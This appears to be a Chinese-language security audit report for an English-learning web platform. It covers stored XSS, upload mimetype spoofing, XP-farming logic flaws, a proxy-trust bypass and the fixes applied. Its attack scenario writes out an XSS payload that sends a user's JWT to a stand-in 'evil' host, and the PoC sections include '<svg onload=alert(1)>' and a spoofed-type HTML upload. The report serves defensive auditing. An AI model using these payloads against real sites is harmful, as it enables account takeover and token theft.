# 安全审计报告 — LearnEnglish 英语学习平台

- **日期**: 2026-10-16
- **范围**: 后端全量（`server/`），重点是 20260803 审计之后新增的 writing / grammar / listening / achievements / notifications / search / upload 切片与前后端对接代码；前端新增面（排行榜/写作历史/语法 quiz/头像上传渲染路径）；npm 依赖
- **审计类型**: 静态白盒审计 + 运行时 PoC 实证（非渗透测试）
- **数据敏感度**: 普通用户数据；含语音录音（`/uploads/audio`），偏隐私
- **审计方法**: 3 个并行只读审计代理按 OWASP 分组深审 + 人工交叉复核 + 运行时 PoC 复现
- **SAST 工具**: `npm audit`（eslint-plugin-security 未安装，建议补充）

## 摘要

- 共发现 **🔴 2 / 🟠 7 / 🟡 18** 个代码问题，外加依赖漏洞（生产依赖 5 项：**1 critical** / 1 high / 2 moderate / 1 low；开发依赖链 36 项，多为 jest 工具链）
- **修复状态（2026-10-16 两轮修复后）**：🔴 2/2 已修 ✅；🟠 7/7 已修 ✅；🟡 14/18 已修（未修：🟡-4 audio 免鉴权下载、🟡-7 JWT localStorage 架构项、🟡-8 前端 FNV 本地哈希、🟡-10 JWT/session 过期配置陷阱）；依赖：npm audit fix 后生产漏洞 5→1（余 1 moderate，需 --force 的 jest 链另计）。最终门禁 lint 0 error / jest 282/282。修复明细见文末「修复实录（第二轮）」
- 20260803 已修复项（C1/C2/H1-H4/M1-M4/L1-L2）经回归核对**全部仍在位**，详见文末清单

---

## 🔴 必须立即修复（均已运行时复现；**两条已于 2026-10-16 修复并复测通过，见各项"修复实录"**）

### 🔴-1 头像/音频上传存储型 XSS：mimetype 可伪造 + 扩展名无白名单 + 静态同源直出【✅ 已修复】

**位置**: `server/routes/upload.js:37-40`（扩展名取自客户端文件名）、`:83-94`（fileFilter 只比对客户端自报 mimetype）、`:98-110`（audio 端点同款）、`server/server.js:129`（`/uploads` express.static 无鉴权直出）、`server/server.js:48`（CSP 关闭，无纵深）

**PoC 实录**（2026-10-16 本机实测）：
```
POST /api/upload/avatar  (字段 avatar=@evil.html; type=image/png)   ← mimetype 伪造
→ {"success":true,"url":"/uploads/avatars/46-1792164165887-195158318.html"}
GET  /uploads/avatars/46-1792164165887-195158318.html
→ 200  content-type=text/html; charset=UTF-8    ← 同源、免登录、脚本可执行
```

**攻击场景**: 任意注册用户上传 `<script>fetch('//evil?'+localStorage.englishLearnJWT)</script>`，multipart 的 Content-Type 填 `image/png`、文件名 `x.html`（`.svg` 同理，SVG 导航即执行脚本）→ 诱导其他用户打开该 URL → 在主站 origin 执行任意 JS → 读取 `localStorage['englishLearnJWT']`（`api.js:26`）→ 账号接管。JWT 存 localStorage 且无 CSP，XSS 一旦成立即等于账号失守。

**修复实录**（2026-10-16，`server/routes/upload.js`）：
- 扩展名改为服务端常量映射（`AVATAR_EXT_BY_MIME`/`AUDIO_EXT_BY_MIME`），`buildStoredFilename` 永不取 `path.extname(originalname)`；客户端文件名再含 `.html/.svg` 也不进落盘路径
- 新增魔数判型（`detectImageMime`/`detectAudioMime`）：落盘后读文件头实证，声明类型与真实内容不符即删文件 + 400「文件内容不是有效的图片/音频」；avatar 与 audio 双端点同款
- 新增防回归测试：`tests/upload.route.test.js` 用例11（伪造 image/png 的 HTML → 400、无 .html 落盘、DB 零调用）、用例12（真 PNG 但文件名 photo.html → 落盘仍为 .png）
- **复测**：PoC 原样重放 → `{"error":"文件内容不是有效的图片"}`；真 PNG 上传回归 200
- 注：🟠-1 的根静态二次暴露 `/server/uploads/` 未修（该路径下扩展名已不可控为 .html，本条 XSS 链已断，但仓库源码暴露仍在，见 🟠-1）；CSP 纵深（🟠-2）未加

### 🔴-2 昵称跨用户存储型 XSS：服务端无字符白名单 + 排行榜 raw innerHTML【✅ 已修复】

**位置**: `server/routes/auth.js:222-234`（nickname 仅校验长度 ≤30，无字符过滤，直入 `user_profiles`）、`server/services/leaderboard.service.js:39,63`（原样下发）、`app.js:11847`（`row.innerHTML = ... + (user.nickname || user.username) + ...`，未转义；同函数 avatarEmoji 同病）

**PoC 实录**：
```
PUT /api/auth/profile {"nickname":"<svg onload=alert(1)>"}  → {"message":"个人资料更新成功"}
GET /api/leaderboard?period=weekly|monthly|all
→ 三个周期均原样回传 "<svg onload=alert(1)>"                 ← 无任何过滤
```
前端 sink（`app.js:11847`）静态确认无转义；任何登录用户打开排行榜页即触发，攻击成本 ≈ 0。

**修复实录**（2026-10-16）：
- 前端 `app.js` 排行榜渲染（原 :11846-11847）：nickname 与 avatarEmoji 均套 `escapeHtml`；好友卡片（原 :11933-11936，social 挂载前的潜伏点）同款加固
- 服务端 `server/routes/auth.js`（PUT /profile）：nickname 字符白名单 `/^[a-zA-Z0-9_\u4e00-\u9fa5·\-\s]+$/`，avatarEmoji 拒绝 `< > " ' \`` 标记字符
- 旁路写入点 `server/routes/state.js`（PUT /api/state 的 nickname/avatarEmoji）：补同款校验
- 新增防回归测试：`tests/auth.route.test.js` 4 用例（`<svg onload>` → 400 零落库、引号事件属性 → 400、`<img>` emoji → 400、正常中文昵称 → 200）
- **复测**：PoC 原样重放 → `{"error":"昵称只能包含中文、字母、数字、空格、下划线、连字符"}`；正常中文/英文昵称 200 放行
- 注：🟡 级相关项（🟡-16 notebook 渲染、🟡-9 .gitignore）未在本轮范围

---

## 🟠 重要（上线前修复）

| # | 位置 | 问题 | 攻击/影响 | 修复 |
|---|---|---|---|---|
| 🟠-1 | `server/server.js:132` | 根目录 `express.static(__dirname, '..')` 把**整个仓库**免鉴权直出：全部后端源码、migrations（库表结构）、`server/logs/requests.log`（访客 IP/UA）、`docs/`（含本审计与在册缺陷）、`jest-result.json`；同时把 `/server/uploads/...` **二次暴露**，单独修 `/uploads` 挂载会被此路径绕过。`.env` 因 dotfile 默认忽略不可读（已核实从未进 git） | 攻击者获得源码+表结构+安全修复清单，精准定位剩余弱点 | static root 改为前端文件白名单目录；或前置中间件对 `/server`、`/logs`、`/docs`、`/tests`、`/.git` 一律 404 |
| 🟠-2 | `server/server.js:48` | `helmet({ contentSecurityPolicy: false })` —— CSP 完全禁用，两个 🔴 XSS 无任何纵深 | XSS 触发后脚本可自由外联窃取 token | 至少 `default-src 'self'; img-src 'self' data: blob:; script-src 'self'`；内联脚本用 nonce |
| 🟠-3 | `server/routes/grammar.js:260-350` | quiz submit 的 `answers` 数组无长度上限，循环内逐条 `await conn.execute` INSERT 且整段单事务持连接（连接池仅 10，`config/database.js:11`） | 登录用户 10 个并发请求 × 6 万条 answers → 长事务占死全部连接，全站 API 阻塞（waitForConnections 队列无界） | `answers.length ≤ 50` 且 ≤ session.total_questions；按 questionId 去重 |
| 🟠-4 | `server/routes/grammar.js:296-365`、`games.js:139-148` | quiz submit：①不校验 questionId 属于本 session；②不去重，同一题重复答对每次都得 XP；③会话状态检查在事务外且 UPDATE 无 `AND status='in_progress'` 守卫 → 并发双提交双 XP | start 一个 3 题会话，submit 塞同一简单题 N 遍 → 单请求 N×xp_reward 直写 `user_profiles.xp`，排行榜/成就失真 | 事务内 `SELECT ... FOR UPDATE`；UPDATE 加状态守卫并校验 affectedRows；题目集合在 start 时落表校验归属 |
| 🟠-5 | `server/server.js:45` + `server/middleware/rateLimiter.js` + 依赖 | `trust proxy` 无条件设 1，且生产依赖 **proxy-addr 1.1.0-2.0.7 critical（CVE：IPv4-mapped IPv6 信任子网 IP 欺骗）**。无反代直连部署时：攻击者每请求轮换 `X-Forwarded-For` → 登录限流（5/min/IP）与全局限流全部失效；sessions 页 IP 审计记录可伪造 | 分布式爆破 + 审计日志污染 | `npm audit fix` 升级 proxy-addr；`trust proxy` 改环境变量门控（仅反代后启用）；session 记录 IP 用 `req.ip` 而非裸 XFF（`authMiddleware.js:69`） |
| 🟠-6 | `server/services/game.service.js:58-95`、`routes/games.js:125` | `/api/games/start` 把每题 `correctAnswer` 明文下发客户端 | 登录用户 /start 直接拿全部答案 → /submit 全对无限刷 XP、秒解锁 perfect_game 成就 | /start 响应剥离 correctAnswer（与 grammar quiz 同款） |
| 🟠-7 | `server/services/grammar.service.js:85-95` | `GET /topics/:id` 的 sampleExercises 未剥 `correct_answer`（同文件 `getExercises:142` 已剥） | 按 id 建映射后 quiz 提交全对，刷 XP/grammar_master | :86 列表去掉该列或 :95 循环 delete |

---

## 🟡 一般（排期修复）

| # | 位置 | 问题 | 建议 |
|---|---|---|---|
| 🟡-1 | `routes/state.js:47-54`、`routes/data.js:110-114` | `PUT /api/state` 客户端可任意设定 xp/level/streak 直接入库（无上限无对账），排行榜完全客户端权威 | clamp + 与学习活动记录对账；长期改事件制 |
| 🟡-2 | `services/listening.service.js:306-312`、`writing.service.js:213-245` | 听力 submit 回传 correctIndex/correctAnswer 且提交无次数上限；写作提交无频控无内容去重（~30XP/篇，限流内可刷 ~3600XP/min） | 剥答案；按 (user,item) 每日上限；内容哈希去重 |
| 🟡-3 | `search.service.js` 等 10+ 处 | LIKE 通配符 `%`/`_` 未转义（`'%' + query + '%'`） | 统一 `escapeLike()` + `ESCAPE '\\'` |
| 🟡-4 | `server/server.js:129` + `upload.js:164` | `/uploads/audio` 用户语音录音免鉴权永久可下载（URL 泄露即长期有效） | audio 子目录挂 authenticateToken |
| 🟡-5 | `routes/auth.js:89-116` | 登录锁定仅按用户名 30 秒：①可被恶意锁号 DoS；②多 IP 爆破约 1.4 万次/天 | 指数退避 + (user, IP) 双维计数 |
| 🟡-6 | `routes/auth.js:24-26,159-161`、`email.js:135-137` | 密码策略仅 ≥6 字符，无复杂度/常见密码黑名单（bcrypt cost 12 本身合格） | ≥8 字符 + top-1k 弱口令黑名单 |
| 🟡-7 | `api.js:18`（架构已知） | JWT 存 localStorage，7 天长效无 refresh；XSS 即丢 token | 短期靠修 XSS+CSP；中期 HttpOnly Cookie + refresh 轮换 |
| 🟡-8 | `app.js:5863-5888` | 本地模式密码 FNV-1a 32 位哈希 + Math.random 兜底盐（本地账号场景） | WebCrypto PBKDF2 或移除本地账号体系；删 `_oldHashPassword` 死代码 |
| 🟡-9 | `.gitignore` | `server/uploads/` 未忽略，`git add -A` 会把用户上传物（含潜在 payload）入库 | 追加 `server/uploads/` |
| 🟡-10 | `authMiddleware.js:47,72` | JWT_EXPIRY 可配置但 session 过期硬编码 7 天，配置陷阱 | 同源变量推导 |
| 🟡-11 | `routes/sessions.js:29` | `isCurrent` 恒 false（空实现），用户可能误删当前会话 | 登录存 token_hash，列表比对返回 |
| 🟡-12 | `middleware/rateLimiter.js:84,94` | keyGenerator 读 `req.user`（不存在，authMiddleware 只设 req.userId）→ uploadLimiter/aiLimiter 恒退化为按 IP，同 NAT 用户互相挤占 | 改 `req.userId` |
| 🟡-13 | `routes/upload.js:222-224` | DELETE 物理删除路径 `path.join(__dirname,'..', file_path)` 无 `/uploads/` 前缀断言（DB 被污染时的二阶遍历；当前写入口为服务端常量，纵深防御项） | 加前缀断言（avatar 清理路径已有同款守卫 `upload.js:125-127`） |
| 🟡-14 | `routes/upload.js:77` | 非 multer 异常 `res.status(400).json({error: err.message})`——系统错误消息（含路径）直返客户端且语义失真 | `next(err)` 交 errorHandler（已有防泄露门控） |
| 🟡-15 | `routes/grammar.js:197-201,448-451,614-620`、`writing.js:158-166` | quiz start `types` 数组无界；`JSON.parse(userAnswer)` 无 try/catch（可稳定制造 500 回滚）；`/search` limit 无钳制；`/analyze` 无上限（最大 5MB 文本全量分析） | 白名单 + 上限 + try/catch |
| 🟡-16 | `app.js:11933-11936,11510-11545` | 好友卡片/错题本 raw innerHTML 拼 nickname/question（好友当前不可达：social 路由未挂载；错题本为自伤面）——**挂载 social 前必须先补 escapeHtml** | 顺手转 textContent/escapeHtml |
| 🟡-17 | `routes/email.js:20-35` | /bind 409 泄露邮箱注册枚举；未验证所有权即覆盖 users.email | 统一"已发送验证邮件"；email 覆盖移到 verify 成功后 |
| 🟡-18 | `server/.env` | 开发凭据 root/123456（仅本机开发可接受，生产必须换独立低权限账号） | 部署前更换 |

## OWASP Top 10 覆盖矩阵

| 类别 | 覆盖 | 发现 |
|---|---|---|
| A01 访问控制失效 | ✅ 全部已挂载路由逐端点核对鉴权+归属 | 🟡-1、🟡-2（刷分组，非未授权访问） |
| A02 加密失效 | ✅ AES-GCM/密钥/bcrypt/随机数 | 🟡-8 |
| A03 注入 | ✅ SQL 全量核查（**未发现可注入点**：插值均为 parseInt 钳制内联/白名单/占位符） | 🔴-2、🟡-3（XSS/LIKE） |
| A04 不安全设计 | ✅ | 🟠-4/6/7、🟡-1/2 |
| A05 安全配置错误 | ✅ helmet/CORS/static/代理 | 🔴-1、🟠-1/2/5 |
| A07 认证失效 | ✅ JWT/session/锁定/限流回归 | 🟠-5、🟡-5/6/7/11/12 |
| A06 过时组件 | ✅ npm audit | 见依赖节 |
| A08 完整性失效 | ✅ 反序列化/CI | 未发现 |
| A09 日志监控 | ✅ requestLogger 不记 body/Authorization | — |
| A10 SSRF | ✅ 无用户可控外呼端点 | 未发现 |

## 依赖漏洞

**生产依赖（运行时暴露）5 项** — `npm audit --omit=dev`：
| 包 | 版本 | 级别 | 说明 | 修复 |
|---|---|---|---|---|
| proxy-addr | 1.1.0-2.0.7 | **critical** | IPv4-mapped IPv6 信任子网 IP 欺骗；与 `trust proxy` 设置复合放大 🟠-5 | `npm audit fix` |
| qs | 2.2.5-6.15.3 | high/moderate ×3 | DoS 类 | `npm audit fix` |
| 另 1 high（braces 链）+ 1 moderate | | | | `npm audit fix` |

**开发依赖链 36 项**（jest 24-30 工具链、braces、browserslist 等）：不影响运行时，建议随 jest 升级一并处理；`npm audit fix --force` 会动大版本，单独排期。

## 运行时 PoC 实证记录

1. **🔴-1**：伪造 `type=image/png` 上传 `evil.html` → 200 入库 → 匿名 `GET /uploads/avatars/…html` → **200, text/html; charset=UTF-8**（利用链闭环；payload 文件已删除）
2. **🔴-2**：`PUT /api/auth/profile` 写入 `<svg onload=alert(1)>` 成功 → `/api/leaderboard?period=weekly/monthly/all` 三个周期**原样回传**（昵称已复位）
3. 已核对 20260803 修复回归：AES 启动校验、bcrypt cost 12、admin 逐次查库、session 真撤销（登出/改密/重置均删行）、CORS 生产校验、5xx 防泄露开关、登录/注册/重置限流挂载、JWT 固定 HS256、重置 token CSPRNG+sha256+FOR UPDATE、忘记密码不枚举、`.env` 未进 git——**全部仍在位**

## 未覆盖项（诚实声明）

- 未做系统性渗透测试（本报告含两条 PoC，但非全量 DAST）；建议上线前用专业 DAST/渗透团队补充
- 未覆盖：messages/groups/reports/speaking 路由（未挂载，挂载前需过审——尤其 messages 的 XSS 潜伏点 🟡-16）、`js/` 模块化前端层、`extract_words.py`
- 需运行时验证的残留项：SVG 导航执行脚本的浏览器实测、grammar 6 万 answers 单事务的实测表现、`/analyze` 5MB 实际耗时、avatar dataURL 边缘逃逸（静态审计未发现路径）
- 无日志监控/告警层面的评估

> 🔴 两条（存储型 XSS）**已于 2026-10-16 修复**：upload.js 扩展名服务端映射 + 魔数实证；app.js escapeHtml + auth.js/state.js 昵称白名单。

## 修复实录（第二轮，2026-10-16，三个并行代理 + 集成验证）

**门禁**：lint 0 error（29 warning 为存量）/ jest **282/282**（23 套件，较修复前 187 新增 95 条防回归）

| 项 | 修复 | 位置 |
|---|---|---|
| 🟠-1 | 根静态封锁中间件：/server /docs /tests /scripts /node_modules /coverage 前缀、所有点文件/点目录、源码类扩展名（.md/.py/.sql/.log/.json 等）、循环 URL 解码防 %252e 绕过；curl 实测 6 条敏感路径全 404、前端资产全 200 | server.js:166-227 |
| 🟠-2 | CSP 启用：default-src 'self'，script-src 'self' + 'unsafe-hashes'（5 个内联 onclick 的精确 sha256，不用 unsafe-inline）；connect-src 放行 open.bigmodel.cn（BYO-Key 直连回退路径，已注释）；浏览器实测零违规 | server.js:47-89 |
| 🟠-3 | quiz answers 硬上限 50 + 按 questionId 去重（重复 400）+ 去重后 ≤ total_questions | grammar.js:285-337、games.js:163 |
| 🟠-4 | 会话行事务内 FOR UPDATE + 收尾 UPDATE 加 status 守卫（affectedRows≠1 → 409）；XP 只按去重且 topic 匹配的题结算；题目清单列缺失，降级口径已注释（加列后可一行切严格） | grammar.js:313-408、games.js:176-281 |
| 🟠-5 | trust proxy 改 TRUST_PROXY 环境变量门控；session 记 IP 改 req.ip；npm audit fix 修 proxy-addr critical（生产漏洞 5→1 moderate） | server.js:43-49、authMiddleware.js:69-71 |
| 🟠-6 | /api/games/start 响应剥离 correctAnswer（判分用落表的 game_session_questions，不依赖客户端回传；前端零调用点已核实） | games.js:118-140 |
| 🟠-7 | topics/:id 的 sampleExercises 剥 correct_answer | grammar.service.js:94-99 |
| 🟡-1 | PUT /api/state 服务端钳制（xp≤1e6、level 随钳后 xp 联动、streak≤3650、dailyXpEarned≤1e4），越界取钳制值 | state.js:8-84 |
| 🟡-2 | listening 响应剥 correctIndex/correctAnswer（前端零消费已核实）+ 同 item 每日 20 次 XP 上限；writing 每日 XP 上限 100（COUNT/SUM 重算已发额度，超额零发放仍保存仍评估） | listening.service.js、writing.service.js |
| 🟡-3 | 新增 utils/escape-like.js，search/vocabulary/reading 共 15+ 处 LIKE 全部转义 + ESCAPE 子句（本机 MySQL 实测字面匹配生效） | search.service.js 等 |
| 🟡-5 | 登录锁定分段退避：5-9 次 30s / 10-19 次 5min / ≥20 次 30min（INTERVAL ? SECOND 参数化） | auth.js:109-123 |
| 🟡-6 | 密码最低 8 位 + 38 项弱口令黑名单（注册/改密/重置三处一致，存量用户不受影响）；新 utils/password-policy.js | auth.js、email.js |
| 🟡-9 | .gitignore 追加 server/uploads/ 与 server/logs/ | .gitignore |
| 🟡-11 | sessions isCurrent 按 token_hash 比对真实现（token_hash 不下发） | sessions.js:9-38 |
| 🟡-12 | uploadLimiter/aiLimiter keyGenerator 改读 req.userId | rateLimiter.js:84,95 |
| 🟡-13/14 | DELETE 物理删除加 /uploads/(avatars\|audio)/ 前缀断言（不匹配只软删）；未知异常 next(err) 交 errorHandler，业务 400 保留中文提示 | upload.js |
| 🟡-15 | quiz types 白名单+≤10；JSON.parse 守卫（畸形输入按答错不再 500 回滚）；grammar search limit≤50；writing /analyze 上限 10000 | grammar.js、writing.js |
| 🟡-17 | /bind 邮箱占用与成功同文案（枚举面关闭，冲突零写入）；「未验证先占位」完整方案（pending_email 列）列遗留 | email.js:19-55 |

**仍未修（排期）**：🟡-4（/uploads/audio 免鉴权下载——建议挂 authenticateToken）、🟡-7（JWT localStorage——架构项，先靠已修的 XSS+CSP 兜底）、🟡-8（前端本地 FNV 哈希——前端在途文件未动）、🟡-10（JWT_EXPIRY 与 session 过期配置陷阱）；另 routes/data.js 的 import XP 写入（data.js 未在本轮范围）、routes/vocabulary.js:569 autocomplete LIKE 未转义、admin/social LIKE 未转义（admin-only/未挂载）。

**集成验证**（合并后）：lint 0 error / jest 282/282；重启实测——6 条敏感路径 404、前端资产 200、CSP 头在位、SPA 五页面（排行榜/写作/AI/游戏/设置）零 CSP 违规且渲染正常。
